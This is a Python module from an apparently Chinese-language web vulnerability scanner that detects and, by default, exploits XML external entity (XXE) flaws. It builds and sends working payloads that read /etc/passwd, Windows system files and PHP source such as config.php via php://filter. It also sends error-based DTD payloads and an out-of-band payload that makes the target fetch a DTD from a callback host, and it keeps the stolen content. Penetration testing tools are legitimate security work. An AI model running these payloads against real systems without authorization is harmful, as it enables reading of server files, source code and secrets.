"""
XXE（XML 外部实体）检测 + 利用模块（主动）
Author: 火柴 | GitHub: huocai250

两级执行：
  1. 存在性判定（always）：内部实体展开 → 响应回显 MARKER 即说明解析器处理实体；
  2. 利用（config.exploit=True，默认开启）：
       - 外部实体读取本地文件（Linux `/etc/passwd`、Windows `win.ini`、
         `docx` 类端点可读 `file://`；PHP 用 `php://filter` 读源码）；
       - 带外（OOB）参数实体：`<!ENTITY % x SYSTEM "http://canary/xxe.dtd">`，
         由你控制的 collaborator 观察回连（DNS/HTTP）；
       - 内联 DTD 报错回显（error-based）：实体不存在时把内容塞进错误信息。
结果会带上「读到的内容片段」作为证据，可直接判断是否真的可读文件。
"""
import re
from core.scanner import BaseScanner
from core.colors import log
from core.version import canary_usable

MARKER = "wvsxxe31337"

# 内部实体展开：若响应回显 MARKER，说明实体被解析（带内、无害，先判存在）
PROBE = f"""<?xml version="1.0"?>
<!DOCTYPE data [ <!ENTITY x "{MARKER}"> ]>
<data>&x;</data>"""

XML_PATHS = ["/", "/api", "/api/xml", "/xmlrpc.php", "/services",
             "/soap", "/ws", "/upload"]

# 文件内容特征：命中即说明外部实体真的读到了文件
FILE_SIGNS = [
    r"root:.*:0:0:", r"\[boot loader\]", r"\[fonts\]", r"daemon:.*:/usr",
    r"\[extensions\]", r"localhost\s+127\.0\.0\.1",
]

# 目标文件（Linux / Windows / PHP 源码）
TARGET_FILES = [
    ("file:///etc/passwd", "Linux /etc/passwd"),
    ("file:///etc/hosts", "Linux /etc/hosts"),
    ("file:///c:/windows/win.ini", "Windows win.ini"),
    ("file:///c:/windows/system32/drivers/etc/hosts", "Windows hosts"),
]

PHP_FILTER = "php://filter/convert.base64-encode/resource="


def build_file_payload(entity_url: str) -> str:
    """构造「外部实体读文件」的 XML。"""
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<!DOCTYPE data [ <!ENTITY xxe SYSTEM "' + entity_url + '"> ]>\n'
        '<data>&xxe;</data>'
    )


def build_oob_payload(canary: str, path: str = "/xxe.dtd") -> str:
    """参数实体 OOB：解析器会去拉取 canary 上的 DTD。"""
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<!DOCTYPE data [ <!ENTITY % remote SYSTEM "http://'
        + canary + path + '"> %remote; ]>\n'
        '<data>x</data>'
    )


def build_error_payload(entity_url: str) -> str:
    """error-based：把文件内容拼进不存在的实体名，解析错误里回显。"""
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<!DOCTYPE data [ <!ENTITY % file SYSTEM "' + entity_url + '">\n'
        '  <!ENTITY % eval "<!ENTITY &#x25; err SYSTEM \'file:///nonexistent/%file;\'>">\n'
        '  %eval; %err; ]>\n<data>x</data>'
    )


class XXEScanner(BaseScanner):
    name = "xxe"
    passive = False

    def run(self):
        log("INFO", "XXE 检测（内部实体 → 外部实体读文件 / OOB）...")
        endpoints = self._endpoints()
        self.map(self._test, endpoints)
        if not endpoints:
            log("INFO", "  未发现可注入 XML 的端点")

    def _endpoints(self):
        eps = set()
        for ip in self.ctx.injection_points:
            eps.add(ip["url"])
        for p in XML_PATHS:
            eps.add(self.url(p))
        return list(eps)

    def _post_xml(self, endpoint, body, content_type="application/xml"):
        headers = {"Content-Type": content_type}
        return self.post(endpoint, data=body.encode("utf-8"), headers=headers)

    def _test(self, endpoint):
        # ---- 阶段 1：存在性 ----
        r = self._post_xml(endpoint, PROBE)
        if r is None or not r.text:
            return None
        body = r.text or ""
        parses = MARKER in body and PROBE not in body
        if not parses:
            if re.search(r"(DOCTYPE is not allowed|external entity|XML parsing|"
                         r"SAXParseException|lxml\.etree)", body, re.I):
                self.add("XXE 注入", "LOW",
                         "端点返回 XML 解析相关信息，建议人工确认是否禁用外部实体",
                         evidence=endpoint, url=endpoint, confidence="疑似")
            return None

        log("VULN", f"[XXE] 端点解析 XML 实体: {endpoint}")
        self.add("XXE 注入", "HIGH",
                 "端点解析 XML 实体（存在 XXE）",
                 evidence=f"内部实体展开回显 @ {endpoint}", url=endpoint,
                 confidence="确认", tag=f"xxe:{endpoint}")

        if not getattr(self.config, "exploit", True):
            return endpoint

        # ---- 阶段 2：外部实体读文件 ----
        for entity_url, label in TARGET_FILES:
            rr = self._post_xml(endpoint, build_file_payload(entity_url))
            if rr is None or not rr.text:
                continue
            content = self._extract_file(rr.text)
            if content:
                log("VULN", f"[XXE-读文件] {label} @ {endpoint}")
                self.add("XXE 注入", "CRITICAL",
                         f"XXE 外部实体读取文件成功: {label}",
                         evidence=f"{entity_url}\n{content[:400]}",
                         url=endpoint, confidence="确认",
                         tag=f"xxe-file:{endpoint}")
                self.ctx.store.add_file(endpoint, label, content[:400])
                break

        # ---- 阶段 3：PHP 源码读取（base64 回显）----
        for target in ("/etc/passwd", "index.php", "config.php"):
            url = PHP_FILTER + target
            rr = self._post_xml(endpoint, build_file_payload(url))
            if rr is None or not rr.text:
                continue
            blob = self._b64_blob(rr.text)
            if blob:
                log("VULN", f"[XXE-PHP filter] {target} @ {endpoint}")
                self.add("XXE 注入", "CRITICAL",
                         f"php://filter 读取源码成功（{target}），可进一步读配置/密钥",
                         evidence=f"{url}\n{blob[:300]}",
                         url=endpoint, confidence="确认",
                         tag=f"xxe-phpfilter:{endpoint}")
                self.ctx.store.add_file(endpoint, f"php://filter{target}", blob[:400])
                break

        # ---- 阶段 4：OOB ----
        canary = getattr(self.config, "canary", "")
        oob = getattr(self.ctx, "oob", None)
        oob_ok = oob is not None and oob.usable()
        if oob_ok or canary_usable(canary):
            token = oob.register("xxe", endpoint) if oob_ok else ""
            if oob_ok:
                host = oob.callback_host(token)
                path = f"/{token}" if oob.mode == "local" else "/xxe.dtd"
            else:
                host, path = canary, "/xxe.dtd"
            rr = self._post_xml(endpoint, build_oob_payload(host, path))
            state = "请求已发出" if rr is not None else "请求失败"
            log("INFO", f"  OOB 探测（{host}）：{state}，请到 collaborator 查看 DNS/HTTP 回连")
            hits = oob.hits(wait=2, token=token) if oob_ok else []
            if hits:
                self.add("XXE 注入", "CRITICAL",
                         "OOB 参数实体回连确认，XXE 可利用（可升级为文件外带）",
                         evidence=f"token={token} 回连 {len(hits)} 次",
                         url=endpoint, confidence="确认",
                         tag=f"xxe-oob:{endpoint}")
            else:
                self.add("XXE 注入", "MEDIUM",
                         "已发送带外（OOB）参数实体，若 collaborator 收到回连即证明可利用"
                         "（可升级为文件外带）",
                         evidence=f"payload → http://{host}{path}",
                         url=endpoint, confidence="疑似",
                         tag=f"xxe-oob:{endpoint}")
        return endpoint

    # ---------- 内容提取 ----------

    def _extract_file(self, body):
        """从响应里抠出实体展开后的文件内容。"""
        for sign in FILE_SIGNS:
            m = re.search(sign, body, re.M)
            if m:
                start = max(0, m.start() - 120)
                return body[start:m.end() + 400].strip()
        return ""

    def _b64_blob(self, body):
        """php://filter 回显的 base64 片段（长度 > 40 且能解码成文本）。"""
        for m in re.finditer(r"[A-Za-z0-9+/=\s]{80,}", body):
            raw = re.sub(r"\s+", "", m.group(0))
            try:
                import base64
                dec = base64.b64decode(raw + "=" * (-len(raw) % 4), validate=False)
            except Exception:
                continue
            text = dec.decode("utf-8", "ignore")
            if any(k in text for k in ("<?php", "root:", "password", "define(")):
                return text[:400]
        return ""
